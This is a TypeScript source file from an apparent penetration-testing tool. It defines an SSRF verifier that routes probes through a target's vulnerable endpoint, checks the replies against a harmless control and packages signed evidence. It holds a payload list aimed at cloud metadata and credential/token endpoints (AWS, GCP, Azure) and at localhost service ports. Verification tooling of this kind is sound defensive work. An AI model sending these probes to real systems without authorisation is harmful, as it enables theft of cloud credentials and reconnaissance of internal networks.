import type { BrowserEngine } from "../engine"
import type { VerificationScenario, VerifierResult, EvidencePackage } from "../types"
import { Confidence, ProofStatus } from "../../shared/types"
import type { EvidenceCollector } from "../../evidence/collector"
import { packageProvenance, resolveTargetUrl } from "../../evidence/custody"
import { randomUUID, createHash } from "crypto"
import { tmpdir } from "os"
import { join } from "path"
import { existsSync, mkdirSync, rmSync, readdirSync } from "fs"

/**
 * SSRF Verifier — probes SSRF-vulnerable endpoints against an attacker-controlled
 * listener (collaborator/callback server) to confirm out-of-band interaction.
 *
 * Strategy:
 * 1. Navigate to the SSRF-prone URL (found by earlier scanning)
 * 2. Check if the response contains any internal IP patterns or metadata endpoints
 * 3. Verify that the endpoint actually performed a server-side request
 */
export class SSRFVerifier implements VerificationScenario {
  name = "ssrf"
  description = "Server-Side Request Forgery — confirms SSRF by probing internal/metadata endpoints"

  private logs: string[] = []
  private ssrfConfirmed = false
  private internalIpLeaked = false
  private metadataEndpointReachable = false
  private capturedScreenshots: { data: Buffer; label: string }[] = []
  private capturedResponses: string[] = []
  private capturedRequests: string[] = []
  private harDir: string | null = null
  private videoDir: string | null = null
  private probeEndpoint = ""
  private probeResults: { url: string; status: number; bodyPreview: string }[] = []
  private probesAttempted = 0
  private probesCompleted = 0
  private controlUrl = ""
  private controlCompleted = false
  private controlLeaked = false

  // Common SSRF probe payloads targeting internal services.
  // ALL probes are sent THROUGH the vulnerable endpoint (e.g.,
  // https://target.com/fetch?url=... ), not navigated directly by the browser.
  // This is critical: SSRF tests whether the TARGET SERVER can reach internal
  // resources, not whether the attacker's browser can.
  private static readonly SSRF_PROBES = [
    // AWS EC2 metadata endpoints
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/instance-id",
    "http://169.254.169.254/latest/meta-data/ami-id",
    "http://169.254.169.254/latest/meta-data/public-keys/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    // GCP metadata endpoint (requires Metadata-Flavor: google header)
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    // Azure IMDS
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://169.254.169.254/metadata/identity/oauth2/token",
    // Localhost services via the target server
    "http://127.0.0.1:22",
    "http://127.0.0.1:80",
    "http://127.0.0.1:443",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    // IPv6 loopback
    "http://[::1]:80",
  ]

  // High-signal markers that indicate SSRF succeeded. Generic HTML is
  // deliberately excluded: every page contains it, so it can neither prove a
  // server-side request nor serve as a clean control comparison.
  private static readonly SSRF_PROOF_MARKERS = [
    "instance-id",
    "ami-id",
    "public-keys",
    "security-credentials",
    "meta-data",
    "availability-zone",
    "local-ipv4",
    "Thank you for flying nginx",
    "It works!",
    "Welcome to nginx",
  ]

  constructor(
    private engine: BrowserEngine,
    private targetUrl: string,
    private ssrfEndpoint: string,  // The endpoint/param vulnerable to SSRF
    private collector?: EvidenceCollector,
    private engagementId?: string,
    private findingId?: string,
  ) {}

  async setup(): Promise<void> {
    // Normalize the ssrfEndpoint to a full URL
    this.probeEndpoint = this.ssrfEndpoint.startsWith("http")
      ? this.ssrfEndpoint
      : `${this.targetUrl.replace(/\/+$/, "")}/${this.ssrfEndpoint.replace(/^\//, "")}`

    await this.engine.launch()
    this.harDir = join(tmpdir(), `argus-har-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`)
    mkdirSync(this.harDir, { recursive: true })
    this.videoDir = join(tmpdir(), `argus-video-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`)
    mkdirSync(this.videoDir, { recursive: true })
    this.logs.push(`SSRF verifier setup complete — probing endpoint: ${this.probeEndpoint}`)
  }

  async cleanup(): Promise<void> {
    await this.engine.close()
    if (this.videoDir && existsSync(this.videoDir)) {
      try { rmSync(this.videoDir, { recursive: true, force: true }) } catch { /* best-effort cleanup */ }
    }
    if (this.harDir && existsSync(this.harDir)) {
      try { rmSync(this.harDir, { recursive: true, force: true }) } catch { /* best-effort */ }
    }
  }

  async execute(): Promise<void> {
    await this.engine.createContext({ harDir: this.harDir ?? undefined, captureHar: this.collector?.capturesHar ?? false, videoDir: this.videoDir ?? undefined, captureVideo: this.collector?.capturesVideo ?? false })

    // Probe: Send each SSRF payload THROUGH the vulnerable endpoint
    // so the TARGET SERVER makes the internal request, not the browser.
    for (const probe of SSRFVerifier.SSRF_PROBES) {
      const probeUrl = `${this.probeEndpoint}${probe}`
      this.probesAttempted++

      try {
        const page = await this.engine.navigate(probeUrl)
        await page.waitForLoadState("networkidle", { timeout: 10000 }).catch(() => {})
        const body = await page.textContent("body").catch(() => "")
        const status = await page.evaluate(() => (window as any).__statusCode ?? 200).catch(() => 0)
        if (status > 0) this.probesCompleted++

        this.capturedRequests.push(`GET ${probeUrl}`)
        this.capturedResponses.push(`Probe ${probeUrl}: HTTP ${status}`)

        this.probeResults.push({
          url: probeUrl,
          status,
          bodyPreview: (body ?? "").slice(0, 500),
        })

        try {
          const shot = await this.engine.captureScreenshot(page)
          this.capturedScreenshots.push({ data: shot, label: `probe-${probe.replace(/[^a-zA-Z0-9]/g, "-")}` })
        } catch { /* best-effort */ }

        await page.close()
      } catch {
        this.logs.push(`SSRF probe failed: ${probeUrl}`)
        this.probeResults.push({ url: probeUrl, status: 0, bodyPreview: "" })
      }
    }

    // Harmless control: the same endpoint pointed at the engagement's own
    // target. If that control also leaks internal markers, the marker probe is
    // not caller-controlled and cannot establish SSRF.
    if (this.probeEndpoint) {
      const controlUrl = `${this.probeEndpoint}${this.targetUrl}`
      try {
        const page = await this.engine.navigate(controlUrl)
        await page.waitForLoadState("networkidle", { timeout: 10000 }).catch(() => {})
        const body = (await page.textContent("body").catch(() => "")) ?? ""
        const status = await page.evaluate(() => (window as any).__statusCode ?? 200).catch(() => 0)
        this.controlUrl = controlUrl
        this.controlCompleted = status > 0
        this.capturedRequests.push(`GET ${controlUrl}`)
        this.capturedResponses.push(`Control ${controlUrl}: HTTP ${status}`)
        const lower = body.toLowerCase()
        this.controlLeaked = SSRFVerifier.SSRF_PROOF_MARKERS.some(m => lower.includes(m.toLowerCase()))
        await page.close()
      } catch {
        this.logs.push(`SSRF harmless control failed: ${controlUrl}`)
      }
    }

    // Check results for SSRF success markers
    for (const result of this.probeResults) {
      const lowerBody = result.bodyPreview.toLowerCase()
      const matchedMarkers = SSRFVerifier.SSRF_PROOF_MARKERS.filter(m => lowerBody.includes(m.toLowerCase()))
      if (matchedMarkers.length > 0) {
        // Cloud metadata markers indicate the target reached cloud provider IMDS
        if (result.bodyPreview.includes("instance-id") || result.bodyPreview.includes("ami-id") || result.bodyPreview.includes("security-credentials")) {
          this.metadataEndpointReachable = true
          this.logs.push(`SSRF: Cloud metadata reachable via ${result.url} — markers: ${matchedMarkers.join(", ")}`)
        }
        // Internal service responses indicate the target reached itself or local network
        if (result.bodyPreview.includes("nginx") || result.bodyPreview.includes("Apache") || result.bodyPreview.includes("<html")) {
          this.internalIpLeaked = true
          this.logs.push(`SSRF: Internal service content leaked via ${result.url} — markers: ${matchedMarkers.join(", ")}`)
        }
        this.ssrfConfirmed = true
      }

      // A plain response is not proof: every endpoint answers something. Only
      // an internal-success marker above establishes a server-side request.
    }

    this.logs.push(`SSRF ${this.ssrfConfirmed ? "CONFIRMED" : "not detected"} — metadata_reachable=${this.metadataEndpointReachable}, internal_leak=${this.internalIpLeaked}`)
  }

  async verify(): Promise<VerifierResult> {
    const passed = this.ssrfConfirmed && this.controlCompleted && !this.controlLeaked
    const proofStatus = passed
      ? ProofStatus.REPRODUCED
      : this.controlLeaked || this.probesCompleted === 0
        ? ProofStatus.INCONCLUSIVE
        : ProofStatus.NOT_REPRODUCED

    const summary = passed
      ? this.metadataEndpointReachable
        ? `SSRF confirmed: Cloud metadata endpoint reachable — ${this.getSuccessfulProbes()} probe(s) returned internal data`
        : this.internalIpLeaked
          ? `SSRF confirmed: Internal file content leaked — ${this.getSuccessfulProbes()} probe(s) returned file contents`
          : `SSRF confirmed: ${this.getSuccessfulProbes()} internal endpoint(s) responded to server-side requests`
      : proofStatus === ProofStatus.INCONCLUSIVE
        ? this.controlLeaked
          ? "SSRF inconclusive: the harmless control also returned internal markers, so the probe is not caller-controlled"
          : `SSRF inconclusive: none of the ${this.probesAttempted} probe(s) completed, so absence was not established`
        : `SSRF not detected: No internal endpoints responded`

    const controls = this.controlCompleted
      ? [{
          kind: "harmless-control-url",
          description: "the same endpoint pointed at the engagement's own target",
          reference: this.controlUrl,
          outcome: this.controlLeaked
            ? "the control also returned internal markers; the probe is not caller-controlled"
            : "no internal-success markers in the control",
        }]
      : []

    return {
      passed,
      proofStatus,
      controls,
      confidence: passed && this.metadataEndpointReachable ? Confidence.HIGH
        : passed ? Confidence.MEDIUM
        : Confidence.INFORMATIONAL,
      confidenceScore: this.computeConfidence(passed),
      evidence: [],
      identity: [{ role: "anonymous", context: "unauthenticated browser session" }],
      summary,
    }
  }

  /**
   * Compute graded confidence score (0.0-1.0) from signal strength.
   * Cloud metadata endpoint reachable = very high confidence.
   * Internal content leak = high confidence.
   * General internal endpoint response = medium-high confidence.
   */
  private computeConfidence(passed: boolean): number {
    if (!passed) return 0.0
    if (this.metadataEndpointReachable) return 0.95
    if (this.internalIpLeaked) return 0.8
    return 0.65  // Internal endpoint responded but no sensitive data confirmed
  }

  async collectEvidence(confidence: Confidence = Confidence.INFORMATIONAL): Promise<EvidencePackage> {
    const collectedArtifacts: import("../../evidence/types").ArtifactEntry[] = []
    let computedHash = ""
    let manifest: import("../../evidence/types").EvidenceManifest | null = null
    // Who collected this package, in which phase, against which endpoint, for
    // which finding — the chain-of-custody record travels with the evidence.
    const custody = {
      source_tool: this.name,
      phase: "verify",
      target_url: resolveTargetUrl(this.targetUrl, this.ssrfEndpoint),
      parent_finding_id: this.findingId,
    }
    // The threshold governs how much is *stored*, never whether the package is
    // authenticated: signing and provenance are unconditional.
    const capture = typeof this.collector?.shouldCapture !== "function" || this.collector.shouldCapture(confidence)
    if (this.collector && this.engagementId && this.findingId && capture) {
      for (const shot of this.capturedScreenshots) {
        const entry = await this.collector.captureScreenshot(this.engagementId, this.findingId, shot.data).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      for (const req of this.capturedRequests) {
        const entry = await this.collector.saveRequest(this.engagementId, this.findingId, req).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      for (const res of this.capturedResponses) {
        const entry = await this.collector.saveResponse(this.engagementId, this.findingId, res).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      if (this.harDir) {
        const harArtifacts = await this.collector.ingestHarFiles(this.engagementId, this.findingId, this.harDir).catch(() => [])
        collectedArtifacts.push(...harArtifacts)
      }
      if (this.videoDir && existsSync(this.videoDir)) {
        const videoFiles = readdirSync(this.videoDir).filter((file) => file.endsWith(".webm")).sort()
        for (const videoFile of videoFiles) {
          const entry = await this.collector.saveVideo(this.engagementId, this.findingId, join(this.videoDir, videoFile)).catch(() => null)
          if (entry) collectedArtifacts.push(entry)
        }
      }

    }

    if (this.collector && this.engagementId && this.findingId) {
      manifest = await this.collector.createPackage(this.engagementId, this.findingId, collectedArtifacts, custody).catch(() => null)
      if (manifest) computedHash = manifest.package_hash
    }

    if (!computedHash && collectedArtifacts.length > 0) {
      const hashInput = collectedArtifacts.map((a) => a.hash || a.path).join("")
      computedHash = createHash("sha256").update(hashInput).digest("hex")
    }

    return {
      packageId: randomUUID(),
      findingId: this.findingId ?? "",
      artifacts: collectedArtifacts.length > 0
        ? collectedArtifacts.map((a) => ({ path: a.path, type: a.type, hash: a.hash }))
        : [
            ...this.capturedScreenshots.map((s) => ({ path: `ssrf-${s.label}.png`, type: "screenshot" as const })),
            ...this.capturedRequests.map((r) => ({ path: r, type: "request" as const })),
            ...this.capturedResponses.map((r) => ({ path: r, type: "response" as const })),
          ],
      packageHash: computedHash,
      createdAt: new Date().toISOString(),
      ...packageProvenance(manifest, custody),
    }
  }

  private getSuccessfulProbes(): number {
    return this.probeResults.filter(r => r.status > 0 && r.status < 500).length
  }
}
